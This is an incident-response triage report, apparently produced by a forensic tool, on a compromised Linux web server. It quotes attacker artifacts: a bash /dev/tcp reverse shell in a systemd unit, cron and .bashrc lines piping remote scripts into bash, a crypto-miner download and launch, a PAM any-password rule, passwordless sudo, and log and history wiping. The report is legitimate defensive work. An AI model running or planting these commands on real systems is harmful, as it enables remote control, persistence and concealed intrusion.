# cinder triage report: web01

- Root examined: `/mnt/evidence/web01` (offline)
- Generated: 2026-12-03T01:23:21Z by cinder 0.1.0
- Evidence bundle: `evidence.tar.gz` (SHA-256 `ede250bff69d3b2c986fefea227c8aa5dccc75b24f63d889ed265b6788b9e430`)
- Timeline: 125 events in `timeline.csv`

## Summary

| Severity | Findings |
| --- | ---: |
| 🟥 critical | 7 |
| 🟧 high | 16 |
| 🟨 medium | 9 |
| 🟦 low | 2 |
| ⬜ info | 0 |

## ATT&CK techniques observed

| Technique | Findings |
| --- | ---: |
| [T1105](https://attack.mitre.org/techniques/T1105/) | 5 |
| [T1496](https://attack.mitre.org/techniques/T1496/) | 4 |
| [T1036](https://attack.mitre.org/techniques/T1036/) | 3 |
| [T1059.004](https://attack.mitre.org/techniques/T1059/004/) | 3 |
| [T1098.004](https://attack.mitre.org/techniques/T1098/004/) | 3 |
| [T1136.001](https://attack.mitre.org/techniques/T1136/001/) | 3 |
| [T1036.005](https://attack.mitre.org/techniques/T1036/005/) | 2 |
| [T1037.004](https://attack.mitre.org/techniques/T1037/004/) | 2 |
| [T1070.003](https://attack.mitre.org/techniques/T1070/003/) | 2 |
| [T1110.001](https://attack.mitre.org/techniques/T1110/001/) | 2 |
| [T1546.004](https://attack.mitre.org/techniques/T1546/004/) | 2 |
| [T1548.001](https://attack.mitre.org/techniques/T1548/001/) | 2 |
| [T1021.004](https://attack.mitre.org/techniques/T1021/004/) | 1 |
| [T1053.003](https://attack.mitre.org/techniques/T1053/003/) | 1 |
| [T1070.002](https://attack.mitre.org/techniques/T1070/002/) | 1 |
| [T1078](https://attack.mitre.org/techniques/T1078/) | 1 |
| [T1078.003](https://attack.mitre.org/techniques/T1078/003/) | 1 |
| [T1098](https://attack.mitre.org/techniques/T1098/) | 1 |
| [T1222.002](https://attack.mitre.org/techniques/T1222/002/) | 1 |
| [T1543.002](https://attack.mitre.org/techniques/T1543/002/) | 1 |
| [T1548.003](https://attack.mitre.org/techniques/T1548/003/) | 1 |
| [T1554](https://attack.mitre.org/techniques/T1554/) | 1 |
| [T1556.003](https://attack.mitre.org/techniques/T1556/003/) | 1 |
| [T1564.001](https://attack.mitre.org/techniques/T1564/001/) | 1 |
| [T1574.006](https://attack.mitre.org/techniques/T1574/006/) | 1 |

## Findings

### 🟥 Non-root account with UID 0

`CIN-A001` · critical · T1136.001, T1078.003 · `/etc/passwd`

```
sysadm:x:0 home=/root shell=/bin/bash
```

### 🟥 setuid file in a user-writable location

`CIN-F001` · critical · T1548.001 · `/var/tmp/. /.s`

```
mode -rwsr-xr-x uid 1000
```

### 🟥 Bash /dev/tcp or /dev/udp network redirection (reverse shell)

`CIN-I003` · critical · T1059.004, T1543.002 · `/etc/systemd/system/dbus-helper.service`:5

```
ExecStart=/bin/bash -c "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1"
```

### 🟥 Successful SSH login after a password-guessing run from the same address

`CIN-L001` · critical · T1110.001, T1078 · `/var/log/auth.log`:31

```
root accepted (password) from 203.0.113.50 after 30 failures
```

1 distinct usernames tried

### 🟥 Local account created

`CIN-L003` · critical · T1136.001 · `/var/log/auth.log`:32

```
sysadm (uid 0)
```

### 🟥 PAM accepts any password (pam_permit as sufficient auth)

`CIN-M001` · critical · T1556.003 · `/etc/pam.d/common-auth`:17

```
auth	sufficient	pam_permit.so
```

### 🟥 Library force-loaded into every process via /etc/ld.so.preload

`CIN-P001` · critical · T1574.006 · `/etc/ld.so.preload`:1

```
/usr/lib/x86_64-linux-gnu/libprocesshider.so
```

### 🟧 Several accounts share one UID

`CIN-A005` · high · T1136.001 · `/etc/passwd`

```
uid 0: root, sysadm
```

### 🟧 setuid file not owned by any package

`CIN-F002` · high · T1548.001 · `/usr/bin/kworkerd`

```
mode -rwsr-xr-x uid 1000
```

### 🟧 Deceptively named directory in a temp location

`CIN-F003` · high · T1564.001 · `/var/tmp/. `

```
'. '
```

### 🟧 ELF executable in a temp directory

`CIN-F004` · high · T1105, T1036 · `/tmp/xmrig`

```
35664 bytes, mode -rwxr-xr-x
```

### 🟧 ELF executable in a temp directory

`CIN-F004` · high · T1105, T1036 · `/var/tmp/. /.s`

```
1265648 bytes, mode -rwsr-xr-x
```

### 🟧 Remote content piped straight into a shell

`CIN-I001` · high · T1105, T1059.004, T1053.003 · `/etc/cron.d/sysupdate`:1

```
*/5 * * * * root curl -fsSL http://198.51.100.7/u.sh | bash
```

### 🟧 Remote content piped straight into a shell

`CIN-I001` · high · T1105, T1059.004, T1546.004 · `/root/.bashrc`:20

```
(curl -s http://198.51.100.7/k | bash &) 2>/dev/null
```

### 🟧 Program executed from a world-writable directory

`CIN-I007` · high · T1036, T1037.004 · `/etc/rc.local`:2

```
nohup /tmp/xmrig -o stratum+tcp://pool.invalid:3333 >/dev/null 2>&1 &
```

### 🟧 Cryptocurrency miner

`CIN-I012` · high · T1496, T1037.004 · `/etc/rc.local`:2

```
nohup /tmp/xmrig -o stratum+tcp://pool.invalid:3333 >/dev/null 2>&1 &
```

### 🟧 Cryptocurrency miner

`CIN-I012` · high · T1496 · `/root/.bash_history`:1

```
wget http://198.51.100.7/xmrig -O /tmp/xmrig
```

### 🟧 Cryptocurrency miner

`CIN-I012` · high · T1496 · `/root/.bash_history`:2

```
chmod +x /tmp/xmrig
```

### 🟧 Cryptocurrency miner

`CIN-I012` · high · T1496 · `/root/.bash_history`:3

```
/tmp/xmrig -o stratum+tcp://pool.invalid:3333 --donate-level 1
```

### 🟧 SSH keys installed for a system account

`CIN-K001` · high · T1098.004 · `/var/www/.ssh/authorized_keys`

```
www-data: 1 key(s)
```

ssh-ed25519 SHA256:PWhMRayMTGWAVwSZ4Fedo2p0sQOsWWoLJX2zjo3DBkg op@kali

### 🟧 Account added to a privileged group

`CIN-L004` · high · T1098 · `/var/log/auth.log`:33

```
www-data -> sudo
```

### 🟧 Passwordless sudo rule

`CIN-S002` · high · T1548.003 · `/etc/sudoers.d/90-www`:1

```
www-data ALL=(ALL) NOPASSWD: ALL
```

### 🟧 Package-owned executable differs from the package database

`CIN-V001` · high · T1554 · `/usr/bin/whoami`

```
coreutils: md5 expected 3449871cc8b6da56…, found aedd6ff8bd5e66ab…
```

### 🟨 Payload downloaded into a world-writable directory

`CIN-I002` · medium · T1105 · `/root/.bash_history`:1

```
wget http://198.51.100.7/xmrig -O /tmp/xmrig
```

### 🟨 Shell history disabled or wiped

`CIN-I009` · medium · T1070.003 · `/root/.bash_history`:7

```
history -c
```

### 🟨 Shell history disabled or wiped

`CIN-I009` · medium · T1070.003, T1546.004 · `/root/.bashrc`:21

```
unset HISTFILE
```

### 🟨 File made immutable with chattr

`CIN-I010` · medium · T1222.002 · `/root/.bash_history`:4

```
chattr +i /etc/cron.d/sysupdate
```

### 🟨 SSH key appended to an authorized_keys file

`CIN-I013` · medium · T1098.004 · `/root/.bash_history`:5

```
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPr5FEjq038WLLZkzhtCrocaBfC4UmQW8ICc8AzaIwtm op@kali' >> /var/www/.ssh/authorized_keys
```

### 🟨 Log files deleted or truncated

`CIN-I016` · medium · T1070.002 · `/root/.bash_history`:6

```
truncate -s0 /var/log/wtmp
```

### 🟨 sshd reads keys from a non-standard location

`CIN-K006` · medium · T1098.004 · `/etc/ssh/sshd_config.d/10-access.conf`:2

```
AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/.keys/%u
```

### 🟨 Executable in a system directory that no package owns

`CIN-V002` · medium · T1036.005 · `/usr/bin/kworkerd`

### 🟨 Executable in a system directory that no package owns

`CIN-V002` · medium · T1036.005 · `/usr/sbin/policy-rc.d`

### 🟦 sshd permits root login with a password

`CIN-K005` · low · T1021.004 · `/etc/ssh/sshd_config.d/10-access.conf`:1

```
PermitRootLogin yes
```

### 🟦 SSH password guessing

`CIN-L005` · low · T1110.001

```
203.0.113.50 (30)
```

1 source addresses with 10+ failures

## Coverage

What each check looked at, and what it could not see.

| Check | Coverage |
| --- | --- |
| indicators | 17 indicators over 50 persistence and history files |
| accounts | 19 accounts |
| sudoers | 1 files |
| ssh | 1 authorized_keys files |
| pam | 16 files |
| kernel-modules | skipped: no kernel module tree (container or minimal image) |
| filesystem | 4235 entries walked (skipped /proc, /sys, /dev, /run, /var/lib/docker, /var/lib/containers, /snap, /nix/store, /var/cache) |
| integrity | dpkg: 399 package executables hashed, 6088 owned paths |
| auth-logs | 33 auth events parsed |
